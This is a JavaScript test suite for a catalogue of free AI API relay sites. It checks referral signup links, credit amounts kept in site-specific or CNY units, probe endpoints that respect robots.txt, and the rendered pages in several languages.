  assert.equal(WUXIANKENENG.homeUrl, 'https://api.wuxiankeneng.top');
  assert.equal(WUXIANKENENG.docsUrl, 'https://api.wuxiankeneng.top/first-request.html');
  assert.equal(WUXIANKENENG.panel, 'sub2api');
  assert.equal(WUXIANKENENG.statusApi, 'https://api.wuxiankeneng.top/api/v1/settings/public');
  assert.equal(WUXIANKENENG.inviteCode, undefined, 'aff 参数在注册链接中自带');
  assert.deepEqual(WUXIANKENENG.endpoints, { anthropic: null, openai: 'https://api.wuxiankeneng.top/v1' });
  assert.equal(WUXIANKENENG.openaiWireApi, 'responses');
  assert.equal(WUXIANKENENG.openaiAuthRequired, true);
  assert.equal(WUXIANKENENG.defaultModel, 'gpt-6.3-astra');
  const plan = creditPlan(WUXIANKENENG);
  assert.equal(plan.unit, 'site-usd');
  assert.equal(plan.signup, 0.5);
  assert.equal(plan.invite, null);
  assert.equal(plan.daily, 0.5);
  assert.equal(plan.resets, false);
  assert.equal(firstDayLabel(plan), '1 站内刀');
  assert.equal(breakdown(plan), '注册 0.5 站内刀 + 首签 0.5 站内刀');
  assert.equal(perDay(plan), '0.5 站内刀/天');
  const all = activeSites(CATALOG);
  const usdOnly = ({ count, best, total }) => ({ count, best, total });
  const withSite = usdTotals(all.map((s) => creditPlan(s)));
  const withoutSite = usdTotals(all.filter((s) => s.id !== 'wuxiankeneng').map((s) => creditPlan(s)));
  assert.deepEqual(usdOnly(withSite), usdOnly(withoutSite), '美元合计、站数和首日最高都不因无限可能 API 变化');
  assert.ok(othersNote(withSite.others).includes('无限可能 API 另发 1 站内刀'));
  assert.deepEqual(auditCredits([WUXIANKENENG], LIVE), []);
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: WUXIANKENENG.id }] }, [WUXIANKENENG]);
  assert.equal(event.text, '新收录 无限可能 API：注册送 0.5 站内刀，每日签到 0.5 站内刀');
  assert.ok(!event.text.includes('$'), '站内刀不能写成美元');
});
test('无限可能 API 在总表第一行，首页、详情和横评都写清 1 站内刀、邀请链接与 Responses 配置', () => {
  const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: CATALOG, live, groups: [], history: HIST });
  const rows = overviewBlocks(md);
  assert.equal(blockSiteName(rows[0]), '无限可能 API');
  const row = rows[0];
  assert.ok(row.includes('<b>1 站内刀</b>') && row.includes('0.5 站内刀/天'));
  assert.ok(row.includes('注册 0.5 站内刀 + 首签 0.5 站内刀'));
  assert.ok(row.includes('OpenAI') && !row.includes('Anthropic'));
  assert.ok(row.includes('<a href="https://api.wuxiankeneng.top/register?aff=DL3GJB6SVB"><b>点此注册 →</b></a>'));
  assert.ok(row.includes('注册链接中已自带'), 'aff 参数由链接自带');
  assert.ok(!row.includes('$'), '站内刀不能写成美元');
  const args = { meta: META, sites: [WUXIANKENENG], live: LIVE, css: '', groups: [], history: HIST };
  const site = renderSitePage({ ...args, site: WUXIANKENENG });
  for (const html of [renderHtml(args), site, renderComparePage(args)]) assert.ok(html.includes('1 站内刀'));
  assert.ok(site.includes('wire_api = &quot;responses&quot;') && site.includes('https://api.wuxiankeneng.top/v1'));
  assert.ok(site.includes('aff=DL3GJB6SVB') && site.includes('0.12'));
  const faq = jsonLd(site).flat().find((x) => x['@type'] === 'FAQPage');
  assert.equal(faq.mainEntity.length, WUXIANKENENG.faq.length);
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：无限可能 API 按 1 站内单位显示，写明邀请链接与 QQ 邮箱注册要求`, () => {
    const args = { meta: META, sites: [WUXIANKENENG], site: WUXIANKENENG, live: { sites: [] }, css: '', catalog };
    const copy = catalog.sites.wuxiankeneng;
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes(`1 ${catalog.ui.siteUnits}`));
      assert.ok(output.includes('https://api.wuxiankeneng.top/register?aff=DL3GJB6SVB'));
    }
    assert.ok(copy.registration.includes('aff=DL3GJB6SVB'));
    assert.ok(copy.remarks.includes('aff=DL3GJB6SVB'));
    assert.ok(!copy.notes.includes('$'), '站内单位不能写成美元');
  });
}
const SITE_12ZX = CATALOG.find((s) => s.id === '12zx');
// 12ZX（Issue #184，https://api.12zx.net）：www.12zx.net robots.txt 禁抓 /auth/，api.12zx.net 禁抓 /api/，
// 定时探测注册入口使用 signupProbeUrl = https://api.12zx.net，网关探测按 relay 面板请求 /v1/models（401）。
// 注册通过主站完整链接 https://www.12zx.net/auth?mode=register&ref=2RC5XYZJ&via=main 完成，再到公益站 OIDC 登录；
// 站内额度按「站内刀」登记（主站 /api/user/exchange 实测 1 算力 = 10 AI 代币），不计入跨站美元合计；
// 仅开放 OpenAI Responses（/v1/responses），/v1/messages 与 /v1/chat/completions 均已关闭。
test('12ZX 排第四：使用指定主站邀请链接、按站内刀登记（≈400 站内刀）且尊重 robots 走 /v1/models 与 Responses 协议', async () => {
  assert.equal(SITE_12ZX.signupUrl, 'https://www.12zx.net/auth?mode=register&ref=2RC5XYZJ&via=main');
  assert.ok(!JSON.stringify(SITE_12ZX).includes('QUTFJ4P2'), '不能残留 Issue #184 的旧邀请码');
  assert.equal(signupProbeUrl(SITE_12ZX), 'https://api.12zx.net');
  assert.equal(SITE_12ZX.homeUrl, 'https://api.12zx.net');
  assert.equal(SITE_12ZX.docsUrl, 'https://api.12zx.net/docs');
  assert.equal(SITE_12ZX.panel, 'relay');
  assert.equal(SITE_12ZX.statusApi, 'https://api.12zx.net/v1/models');
  assert.equal(SITE_12ZX.inviteCode, undefined, 'ref 参数在注册链接中自带并由 OIDC 传递');
  assert.deepEqual(SITE_12ZX.endpoints, { anthropic: null, openai: 'https://api.12zx.net/v1' });
  assert.equal(SITE_12ZX.openaiWireApi, 'responses');
  assert.equal(SITE_12ZX.openaiAuthRequired, true);
  assert.equal(SITE_12ZX.defaultModel, 'gpt-6.3-astra');
  const probed = await probeSite(SITE_12ZX, async (url) =>
    url === 'https://api.12zx.net/v1/models' ? { status: 401, ok: false, ms: 120 } : { status: 0, ok: false, error: 'unexpected' },
  );
  assert.equal(probed.apiOk, true);
  assert.equal(probed.pricingOk, false);
  const plan = creditPlan(SITE_12ZX);
  assert.equal(plan.unit, 'site-usd');
  assert.equal(plan.signup, null);
  assert.equal(plan.invite, 300);
  assert.equal(plan.daily, 100);
  assert.equal(plan.approx, true);
  assert.equal(plan.resets, false);
  assert.equal(firstDayLabel(plan), '≈400 站内刀');
  assert.equal(breakdown(plan), '本页邀请 300 站内刀 + 首签 ≈100 站内刀');
  assert.equal(perDay(plan), '≈100 站内刀/天');
  const all = activeSites(CATALOG);
  const usdOnly = ({ count, best, total }) => ({ count, best, total });
  const withSite = usdTotals(all.map((s) => creditPlan(s)));
  const withoutSite = usdTotals(all.filter((s) => s.id !== '12zx').map((s) => creditPlan(s)));
  assert.deepEqual(usdOnly(withSite), usdOnly(withoutSite), '美元合计、站数和首日最高都不因 12ZX 变化');
  assert.ok(othersNote(withSite.others).includes('12ZX 另发 ≈400 站内刀'));
  assert.deepEqual(auditCredits([SITE_12ZX], LIVE), []);
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: SITE_12ZX.id }] }, [SITE_12ZX]);
  assert.equal(event.text, '新收录 12ZX：邀请再加 300 站内刀，每日签到 100 站内刀');
  assert.ok(!event.text.includes('$'), '站内刀不能写成美元');
});
test('12ZX 在总表第四行，首页、详情和横评都写清 ≈400 站内刀、邀请链接、Responses 配置与 24h 过期提醒', () => {
  const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: CATALOG, live, groups: [], history: HIST });
  const rows = overviewBlocks(md);
  assert.equal(blockSiteName(rows[13]), '12ZX');
  const row = rows[13];
  assert.ok(row.includes('<b>≈400 站内刀</b>') && row.includes('≈100 站内刀/天'));
  assert.ok(row.includes('本页邀请 300 站内刀 + 首签 ≈100 站内刀'));
  assert.ok(row.includes('OpenAI') && !row.includes('Anthropic'));
  assert.ok(row.includes('<a href="https://www.12zx.net/auth?mode=register&amp;ref=2RC5XYZJ&amp;via=main"><b>点此注册 →</b></a>'));
  assert.ok(row.includes('注册链接中已自带'), 'ref 参数由链接自带');
  assert.ok(!row.includes('$'), '站内刀不能写成美元');
  const args = { meta: META, sites: [SITE_12ZX], live: LIVE, css: '', groups: [], history: HIST };
  const site = renderSitePage({ ...args, site: SITE_12ZX });
  for (const html of [renderHtml(args), site, renderComparePage(args)]) assert.ok(html.includes('≈400 站内刀'));
  assert.ok(site.includes(`href="${SITE_12ZX.signupUrl.replace(/&/g, '&amp;')}"`));
  assert.ok(site.includes('wire_api = &quot;responses&quot;') && site.includes('base_url = &quot;https://api.12zx.net/v1&quot;'));
  assert.ok(site.includes('ref=2RC5XYZJ') && site.includes('<li>Telegram 公益中转交流群：https://t.me/GRP_12ZX</li>') && site.includes('24 小时'));
  assert.ok(!site.includes('QUTFJ4P2') && !site.includes('$300') && !site.includes('$400') && !site.includes('$1000'));
  const faq = jsonLd(site).flat().find((x) => x['@type'] === 'FAQPage');
  assert.equal(faq.mainEntity.length, SITE_12ZX.faq.length);
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：12ZX 按 ≈400 站内单位显示，写明邀请链接、Responses 协议与 24 小时过期提醒`, () => {
    const args = { meta: META, sites: [SITE_12ZX], site: SITE_12ZX, live: { sites: [] }, css: '', catalog };
    const copy = catalog.sites['12zx'];
    const md = renderLocalizedReadme(args);
    assert.ok(md.includes(`≈400 ${catalog.ui.siteUnits}`));
    assert.ok(md.includes(`(${SITE_12ZX.signupUrl})`));
    const escapedHref = `href="${SITE_12ZX.signupUrl.replace(/&/g, '&amp;')}"`;
    for (const html of [renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(html.includes(`≈400 ${catalog.ui.siteUnits}`));
      assert.ok(html.includes(escapedHref));
    }
    assert.ok(copy.registration.includes('ref=2RC5XYZJ'));
    assert.ok(copy.remarks.includes('ref=2RC5XYZJ'));
    assert.ok(!JSON.stringify(copy).includes('QUTFJ4P2'));
    assert.ok(!copy.notes.includes('$') && !copy.summary.includes('$') && !copy.registration.includes('$') && !copy.remarks.includes('$'), '站内单位不能写成美元');
  });
}
const PIRTEN = CATALOG.find((s) => s.id === 'pirten');
// Pirten 开发者计划（Issue #267，https://free.pirten.com）：sub2api 面板，商业编程对话数据授权合作模式（非公益站），
// 默认无限额度使用唯一模型 gpt-6.3-astra，按通过率自动升降并发（初始 2 并发，最高 32 并发）；
// 仅支持 @qq.com 邮箱注册并须在 /contribute 完成年满 18 周岁核验与手动签署授权协议，接口仅收纯文本；
// 开放 Anthropic Messages（https://free.pirten.com）与 OpenAI Responses（https://free.pirten.com/v1，/v1/chat/completions 默认关闭）。
test('Pirten 开发者计划排第五：无限额度说明不计入美元合计，使用 sub2api 探测与 Anthropic + OpenAI Responses 双协议', async () => {
  assert.equal(PIRTEN.signupUrl, 'https://free.pirten.com/?ref=77BE2CCY');
  assert.equal(signupProbeUrl(PIRTEN), PIRTEN.signupUrl);
  assert.equal(PIRTEN.homeUrl, 'https://free.pirten.com');
  assert.equal(PIRTEN.docsUrl, 'https://free.pirten.com/contribute');
  assert.equal(PIRTEN.panel, 'sub2api');
  assert.equal(PIRTEN.statusApi, 'https://free.pirten.com/api/v1/settings/public');
  assert.equal(PIRTEN.inviteCode, undefined, 'ref 参数在注册链接中自带，公开配置 invitation_code_enabled=false');
  assert.deepEqual(PIRTEN.endpoints, { anthropic: 'https://free.pirten.com', openai: 'https://free.pirten.com/v1' });
  assert.equal(PIRTEN.openaiWireApi, 'responses');
  assert.equal(PIRTEN.openaiAuthRequired, true);
  assert.equal(PIRTEN.defaultModel, 'gpt-6.3-astra');
  const probed = await probeSite(PIRTEN, async (url) =>
    url === 'https://free.pirten.com/api/v1/settings/public'
      ? {
          ok: true,
          status: 200,
          ms: 150,
          json: {
            code: 0,
            message: 'success',
            data: {
              site_name: 'Pirten 开发者计划',
              registration_enabled: true,
              email_verify_enabled: true,
              turnstile_enabled: true,
              payment_enabled: false,
              registration_email_suffix_whitelist: ['@qq.com'],
            },
          },
        }
      : { ok: false, error: 'unexpected' },
  );
  assert.equal(probed.apiOk, true);
  assert.equal(probed.systemName, 'Pirten 开发者计划');
  assert.equal(probed.registerOpen, true);
  assert.equal(probed.topupEnabled, false);
  const plan = creditPlan(PIRTEN);
  assert.equal(plan.firstDay, null, '无限额度商业合作模式不捏造美元数值');
  assert.equal(plan.invite, null, '邀请奖励为站内礼品卡兑换额度，不计入新人首日 API 额度');
  assert.equal(plan.daily, null);
  assert.match(plan.note, /默认无限额度/);
  assert.match(perDay(plan), /2 并发.*32 并发/);
  const all = activeSites(CATALOG);
  const usdOnly = ({ count, best, total }) => ({ count, best, total });
  const withSite = usdTotals(all.map((s) => creditPlan(s)));
  const withoutSite = usdTotals(all.filter((s) => s.id !== 'pirten').map((s) => creditPlan(s)));
  assert.deepEqual(usdOnly(withSite), usdOnly(withoutSite), '美元合计、站数和首日最高都不因 Pirten 开发者计划变化');
  assert.deepEqual(auditCredits([PIRTEN], LIVE), []);
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: PIRTEN.id }] }, [PIRTEN]);
  assert.equal(event.text, `新收录 Pirten 开发者计划：${PIRTEN.credits.note}`);
  assert.ok(!event.text.includes('$'), '不能写成美元金额');
});
test('Pirten 开发者计划在总表第五行，首页、详情和横评都写清数据授权合作、纯文本限制与双协议配置', () => {
  const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: CATALOG, live, groups: [], history: HIST });
  const rows = overviewBlocks(md);
  assert.equal(blockSiteName(rows[12]), 'Pirten 开发者计划');
  const row = rows[12];
  assert.ok(row.includes('默认无限额度'));
  assert.ok(row.includes('Anthropic + OpenAI'));
  assert.ok(row.includes('<b>gpt-6.3-astra</b>'));
  assert.ok(row.includes('<a href="https://free.pirten.com/?ref=77BE2CCY"><b>点此注册 →</b></a>'));
  assert.ok(row.includes('注册链接中已自带'), 'ref 参数由链接自带');
  assert.ok(!row.includes('$'), '不能写成美元金额');
  const args = { meta: META, sites: [PIRTEN], live: LIVE, css: '', groups: [], history: HIST };
  const site = renderSitePage({ ...args, site: PIRTEN });
  for (const html of [renderHtml(args), site, renderComparePage(args)]) assert.ok(html.includes('默认无限额度'));
  assert.ok(site.includes(`href="${PIRTEN.signupUrl}"`));
  assert.ok(site.includes('export ANTHROPIC_BASE_URL=&quot;https://free.pirten.com&quot;'));
  assert.ok(site.includes('wire_api = &quot;responses&quot;') && site.includes('base_url = &quot;https://free.pirten.com/v1&quot;'));
  assert.ok(site.includes('ref=77BE2CCY') && site.includes('OVH') && site.includes('只收文本'));
  const faq = jsonLd(site).flat().find((x) => x['@type'] === 'FAQPage');
  assert.equal(faq.mainEntity.length, PIRTEN.faq.length);
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：Pirten 开发者计划保留邀请链接、@qq.com 与数据授权合作提醒`, () => {
    const args = { meta: META, sites: [PIRTEN], site: PIRTEN, live: { sites: [] }, css: '', catalog };
    const copy = catalog.sites.pirten;
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes(PIRTEN.signupUrl));
      assert.ok(output.includes(copy.dailyNote));
      assert.ok(output.includes('gpt-6.3-astra'));
    }
    assert.ok(copy.registration.includes('ref=77BE2CCY'));
    assert.ok(copy.remarks.includes('ref=77BE2CCY'));
    assert.ok(!copy.notes.includes('$') && !copy.summary.includes('$') && !copy.registration.includes('$') && !copy.remarks.includes('$'));
  });
}
const LLMLUX = CATALOG.find((s) => s.id === 'llmlux');
// LLMlux（https://llmlux.com）：中转站榜单第 5，自研面板无 /api/status 与 /api/pricing，robots.txt 禁抓 /api/、放行 /v1/，
// 存活探测按 relay 面板走 https://llmlux.com/v1/models（不带 key 返回 401）；
// 站内余额按人民币 1:1 计价（非美元），注册即送 ¥0.5 + 每日签到 ¥0.1（累积不清零，首日合计 ¥0.6），排除在美元合计之外；
// 在架 310 个模型（含绘图/视频/音乐）公开于 https://llmlux.com/pricing，原生支持 Anthropic 与 OpenAI 双协议。
test('LLMlux 排中转站第五：注册 ¥0.5 + 每日签到 ¥0.1 按人民币登记不计入美元合计，尊重 robots 走 /v1/models（401）与双协议', async () => {
  assert.equal(LLMLUX.board, 'relay');
  assert.equal(LLMLUX.signupUrl, 'https://llmlux.com/login?c=c_g7niflo2');
  assert.equal(signupProbeUrl(LLMLUX), LLMLUX.signupUrl);
  assert.equal(LLMLUX.homeUrl, 'https://llmlux.com');
  assert.equal(LLMLUX.docsUrl, 'https://llmlux.com/docs');
  assert.equal(LLMLUX.panel, 'relay');
  assert.equal(LLMLUX.statusApi, 'https://llmlux.com/v1/models');
  assert.equal(LLMLUX.pricingApi, null, '自研面板无 /api/pricing 且 robots.txt 禁止抓取 /api/');
  assert.equal(LLMLUX.inviteCode, undefined, 'c=c_g7niflo2 参数在注册链接中自带');
  assert.deepEqual(LLMLUX.endpoints, { anthropic: 'https://llmlux.com', openai: 'https://llmlux.com/v1' });
  const probed = await probeSite(LLMLUX, async (url) =>
    url === 'https://llmlux.com/v1/models' ? { status: 401, ok: false, ms: 95 } : { status: 0, ok: false, error: 'unexpected' },
  );
  assert.equal(probed.apiOk, true);
  assert.equal(probed.pricingOk, false);
  const plan = creditPlan(LLMLUX);
  assert.equal(plan.unit, 'cny');
  assert.equal(plan.signup, 0.5);
  assert.equal(plan.invite, null);
  assert.equal(plan.daily, 0.1);
  assert.equal(plan.resets, false, '每日签到累积不清零');
  assert.equal(firstDayLabel(plan), '¥0.6');
  assert.equal(breakdown(plan), '注册 ¥0.5 + 首签 ¥0.1');
  assert.equal(perDay(plan), '¥0.1/天');
  const all = activeSites(CATALOG);
  const usdOnly = ({ count, best, total }) => ({ count, best, total });
  const withSite = usdTotals(all.map((s) => creditPlan(s)));
  const withoutSite = usdTotals(all.filter((s) => s.id !== 'llmlux').map((s) => creditPlan(s)));
  assert.deepEqual(usdOnly(withSite), usdOnly(withoutSite), '美元合计、站数和首日最高都不因 LLMlux 变化');
  assert.ok(othersNote(withSite.others).includes('LLMlux 另发 ¥0.6'), 'LLMlux 进「非美元站」单独说明');
  assert.deepEqual(auditCredits([LLMLUX], LIVE), []);
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: LLMLUX.id }] }, [LLMLUX]);
  assert.equal(event.text, '新收录 LLMlux：注册送 ¥0.5，每日签到 ¥0.1');
  assert.ok(!event.text.includes('$'), '人民币额度不能写成美元');
});
test('LLMlux 在中转站榜单第五行，首页、详情和横评都写清 ¥0.6 人民币额度、310 模型与双协议配置', () => {
  const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: CATALOG, live, groups: [], history: HIST });
  const rows = overviewBlocks(md);
  assert.equal(blockSiteName(rows[4]), 'LLMlux');
  const row = rows[4];
  assert.ok(row.includes('<b>¥0.6</b>') && row.includes('¥0.1/天'));
  assert.ok(row.includes('注册 ¥0.5 + 首签 ¥0.1'));
  assert.ok(row.includes('Anthropic + OpenAI'));
  assert.ok(row.includes('310 模型'));
  assert.ok(row.includes('<a href="https://llmlux.com/login?c=c_g7niflo2"><b>点此注册 →</b></a>'));
  assert.ok(row.includes('注册链接中已自带'), 'c=c_g7niflo2 参数由链接自带');
  assert.ok(!row.includes('$'), '人民币额度不能写成美元');
  const args = { meta: META, sites: [LLMLUX], live: LIVE, css: '', groups: [], history: HIST };
  const site = renderSitePage({ ...args, site: LLMLUX });
  for (const html of [renderHtml(args), site, renderComparePage(args)]) assert.ok(html.includes('¥0.6'));
  assert.ok(site.includes(`href="${LLMLUX.signupUrl}"`));
  assert.ok(site.includes('export ANTHROPIC_BASE_URL=&quot;https://llmlux.com&quot;'));
  assert.ok(site.includes('base_url = &quot;https://llmlux.com/v1&quot;'));
  const pricingUrls = [...site.matchAll(/https:\/\/[A-Za-z0-9.-]+\/pricing\b/g)].map(([u]) => new URL(u));
  assert.ok(site.includes('c=c_g7niflo2') && site.includes('Cloudflare'));
  assert.ok(pricingUrls.some((u) => u.origin === LLMLUX.homeUrl && u.pathname === '/pricing'));
  const faq = jsonLd(site).flat().find((x) => x['@type'] === 'FAQPage');
  assert.equal(faq.mainEntity.length, LLMLUX.faq.length);
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：LLMlux 按人民币 ¥0.6 显示，保留邀请链接、公开价格页与无美元符号混淆`, () => {
    const args = { meta: META, sites: [LLMLUX], site: LLMLUX, live: { sites: [] }, css: '', catalog };
    const copy = catalog.sites.llmlux;
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes('¥0.6'));
      assert.ok(output.includes('¥0.1'));
      assert.ok(output.includes(LLMLUX.signupUrl));
    }
    assert.ok(copy.registration.includes('c=c_g7niflo2'));
    assert.ok(copy.remarks.includes('c=c_g7niflo2'));
    const remarkPricingUrls = [...copy.remarks.matchAll(/https:\/\/[A-Za-z0-9.-]+\/pricing\b/g)].map(([u]) => new URL(u));
    assert.ok(remarkPricingUrls.some((u) => u.origin === LLMLUX.homeUrl && u.pathname === '/pricing'));
    assert.ok(!copy.notes.includes('$') && !copy.summary.includes('$') && !copy.registration.includes('$') && !copy.remarks.includes('$'), '人民币额度不能写成美元');
    if (locale.id !== 'zh-TW') {
      assert.ok(!renderLocalizedReadme(args).includes('等 310 模型'), `${locale.id}：模型摘要不应泄漏简体中文`);
    }
  });
}
const DOCODE = CATALOG.find((s) => s.id === 'docode');
// ai.docode.life / ai.docode.pro 和 docode.cc 是同一台服务器，证书却只签了 docode.cc：
// 2026-09-25 把注册链接换成 ai.docode.life 后，访客点进去就是浏览器证书报错，死链巡检也从此天天 ✖
test('DoCode 注册链接走证书有效的主域名 docode.cc，展示与健康检查一致，邀请码不变', () => {
  assert.equal(DOCODE.signupUrl, 'https://docode.cc/register?aff=zMRe');
  assert.equal(new URL(DOCODE.signupUrl).host, new URL(DOCODE.homeUrl).host);
  assert.equal(signupProbeUrl(DOCODE), DOCODE.signupUrl);
  assert.equal(DOCODE.inviteCode, 'zMRe');
  assert.deepEqual(DOCODE.endpoints, { anthropic: 'https://docode.cc', openai: 'https://docode.cc/v1' });
});
const FLUSHAPI_ARCHIVED = CATALOG.find((s) => s.id === 'flushapi');
// OAuth、额度与模型渲染仍使用未归档样例，真实目录的归档状态在下方单独校验。
const FLUSHAPI = { ...FLUSHAPI_ARCHIVED, archived: undefined };
test('FlushAPI 因 HTTP 522 归档，历史邀请链接与公开接口保留', () => {
  assert.equal(isArchived(FLUSHAPI_ARCHIVED), true);
  assert.equal(archivedAt(FLUSHAPI_ARCHIVED), '2026-10-30');
  assert.match(archivedReason(FLUSHAPI_ARCHIVED), /HTTP 522/);
  assert.equal(FLUSHAPI_ARCHIVED.signupUrl, 'https://flushapi.fun/sign-up?aff=WBF3');
  assert.equal(signupProbeUrl(FLUSHAPI_ARCHIVED), FLUSHAPI_ARCHIVED.signupUrl);
  assert.equal(FLUSHAPI_ARCHIVED.statusApi, 'https://flushapi.fun/api/status');
  assert.equal(FLUSHAPI_ARCHIVED.pricingApi, 'https://flushapi.fun/api/pricing');
});
test('FlushAPI 未归档样例保留历史额度：首日 $22.5 = 注册 $15 + 邀请 $7.5', () => {
  const plan = creditPlan(FLUSHAPI);
  assert.equal(plan.signup, 15);
  assert.equal(plan.invite, 7.5);
  assert.equal(plan.firstDay, 22.5);
  assert.equal(plan.daily, null, '签到数额公告与接口都没写，不编数字');
  assert.match(plan.note, /公告/);
  assert.deepEqual(usdTotals([plan]), { count: 1, best: 22.5, total: 22.5, resetting: false, others: [] });
  assert.deepEqual(auditCredits([FLUSHAPI], LIVE), []);
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: FLUSHAPI.id }] }, [FLUSHAPI]);
  assert.equal(event.type, 'site_added');
  assert.equal(event.text, `新收录 ${FLUSHAPI.name}：注册送 $15，邀请再加 $7.5`);
});
test('不抓 robots 禁止的邀请路径，展示链接仍保持原样', () => {
  assert.equal(signupProbeUrl(MIRASIM), 'https://mirasim.ai/pricing');
  assert.equal(signupProbeUrl(SITE), SITE.signupUrl);
  assert.equal(MIRASIM.statusApi, 'https://mirasim.ai/pricing');
  assert.equal(MIRASIM.panel, 'relay');
});
test('Mirasim 恢复在架：首日 $15 = 完成新手引导 $5 + 本页邀请 $10，300 额度只写成邀请人阶梯奖励', () => {
  assert.equal(isArchived(MIRASIM), false);
  assert.equal(MIRASIM.subscription, undefined, 'Go 套餐已下线，不再登记订阅');
  const plan = creditPlan(MIRASIM);
  assert.equal(plan.unit, 'usd');
  assert.equal(plan.signup, 5);
  assert.equal(plan.invite, 10);
  assert.equal(plan.firstDay, 15, '300 是邀请人按人数阶梯累计的上限，不能算进新人首日额度');
  assert.equal(breakdown(plan), '完成新手引导 $5 + 本页邀请 $10');
  assert.deepEqual(auditCredits([MIRASIM], LIVE), []);
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: MIRASIM.id }] }, [MIRASIM]);
  assert.equal(event.text, '新收录 Mirasim：注册送 $5，邀请再加 $10');

  const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: CATALOG, live, groups: [], history: HIST });
  const rows = overviewBlocks(md);
  assert.deepEqual(rows.slice(0, 6).map(blockSiteName), ['无限可能 API', 'OpenDesign Router', 'DoCode', 'Redapi', 'LLMlux', 'Mirasim']);
  const row = rows[5];
  assert.ok(row.includes('<b>$15</b>') && row.includes('完成新手引导 $5 + 本页邀请 $10'));
  assert.ok(row.includes('<a href="https://mirasim.ai/r/a-yajgc4p8"><b>点此注册 →</b></a>'));
  assert.ok(row.includes('注册链接中已自带'), '邀请码在 /r/ 路径里，链接自带');
  assert.ok(row.includes('邀请好友最高累计 300 额度') && row.includes('约合 $3000 GPT 用量'));
  assert.ok(!row.includes('<b>$300</b>') && !row.includes('<b>$315</b>'));
  for (const text of [MIRASIM.subtitle, ...MIRASIM.caveats]) assert.ok(!/注册(?:即)?送 ?\$?300/.test(text));
});
test('Mirasim 详情页：邀请阶梯、限时 10 倍折算口径与站点专属 FAQ 都可见', () => {
  const args = { meta: META, sites: [MIRASIM], live: LIVE, css: '', groups: [], history: HIST };
  const html = renderSitePage({ ...args, site: MIRASIM, history: HIST });
  assert.match(html, /50 人 \+190/);
  assert.match(html, /GPT-6\.2 Astra \/ Sol 限时 10 倍 token/);
  assert.match(html, /https:\/\/mirasim\.ai\/invite\/rules/);
  assert.ok(!html.includes('ANTHROPIC_BASE_URL'));
  const faq = jsonLd(html).flat().find((x) => x['@type'] === 'FAQPage');
  assert.equal(faq.mainEntity.length, MIRASIM.faq.length);
});
test('自带 Key 免费不是赠送 API 额度，不增加美元合计或站点数', () => {
  const plan = creditPlan(GO_SAMPLE);
  assert.equal(plan.firstDay, null);
  assert.equal(plan.invite, null);
  assert.match(plan.note, /赠额未公示/);
  assert.deepEqual(usdTotals([creditPlan(SITE), plan]), usdTotals([creditPlan(SITE)]));
  assert.deepEqual(auditCredits([GO_SAMPLE], LIVE), []);
  assert.equal(estimateTurns(GO_SAMPLE, TOKEN_SNAP), null);
});
test('只有免费范围的站，收录事件说明免费范围，不捏造美元额度', () => {
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: GO_SAMPLE.id }] }, [GO_SAMPLE]);
  assert.equal(event.text, `新收录 Mirasim：${GO_SAMPLE.credits.note}`);
});
test('Go 样例的免费范围与有条件赠月显示到页面，不套用注册即送的 FAQ', () => {
  const args = { meta: META, sites: [GO_SAMPLE], live: LIVE, css: '', groups: [], history: HIST };
  for (const output of [renderHtml(args), renderReadme(args), renderComparePage(args)]) {
    assert.ok(output.includes(GO_SAMPLE.credits.note));
  }
  const html = renderSitePage({ ...args, site: GO_SAMPLE, history: HIST });
  assert.match(html, /模型与套餐说明/);
  assert.match(html, /三人都开通 Go 后/);
  assert.ok(!html.includes('退出登录再重新登录一次通常就到账'));
  assert.ok(!html.includes('ANTHROPIC_BASE_URL'));
  const faq = jsonLd(html).flat().find((x) => x['@type'] === 'FAQPage');
  assert.equal(faq.mainEntity.length, GO_SAMPLE.faq.length);
});

console.log('Go 套餐价量展示：月费、窗口、模型用量同时可见');
test('订阅独立记录价格、5 小时窗口和三档估算，不拼成美元赠额', () => {
  const sub = subscriptionPlan(GO_SAMPLE);
  assert.equal(sub.price, '$1/月');
  assert.equal(sub.listPrice, null);
  assert.equal(sub.label, 'Go套餐 $1/月');
  assert.equal(sub.window, '每 5 小时');
  assert.deepEqual(sub.estimates.map((e) => [e.model, e.amount]), [
    ['Kimi K3', '≈130 次'], ['GLM 5.3 Flash', '≈1,900 次'], ['DS 4.1 Flash', '≈7,800 次'],
